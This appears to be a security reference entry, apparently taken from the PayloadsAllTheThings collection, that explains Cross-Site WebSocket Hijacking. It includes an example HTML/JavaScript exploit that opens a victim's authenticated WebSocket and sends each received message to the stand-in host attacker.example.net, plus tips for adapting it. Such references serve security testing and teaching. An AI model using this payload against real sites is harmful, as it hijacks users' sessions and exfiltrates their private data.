---
id: patt-web-sockets-cross-site-websocket-hijacking-cswsh
name: Web Sockets — Cross-Site WebSocket Hijacking (CSWSH)
description: If the WebSocket handshake is not correctly protected using a CSRF token or a
tags: [web, payloadsallthethings, websocket, ws]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Web Sockets/README.md
---

## Cross-Site WebSocket Hijacking (CSWSH)

If the WebSocket handshake is not correctly protected using a CSRF token or a
nonce, it's possible to use the authenticated WebSocket of a user on an
attacker's controlled site because the cookies are automatically sent by the
browser. This attack is called Cross-Site WebSocket Hijacking (CSWSH).

Example exploit, hosted on an attacker's server, that exfiltrates the received
data from the WebSocket to the attacker:

```html
<script>
  ws = new WebSocket('wss://vulnerable.example.com/messages');
  ws.onopen = function start(event) {
    ws.send("HELLO");
  }
  ws.onmessage = function handleReply(event) {
    fetch('https://attacker.example.net/?'+event.data, {mode: 'no-cors'});
  }
  ws.send("Some text sent to the server");
</script>
```

You have to adjust the code to your exact situation. E.g. if your web
application uses a `Sec-WebSocket-Protocol` header in the handshake request,
you have to add this value as a 2nd parameter to the `WebSocket` function call
in order to add this header.
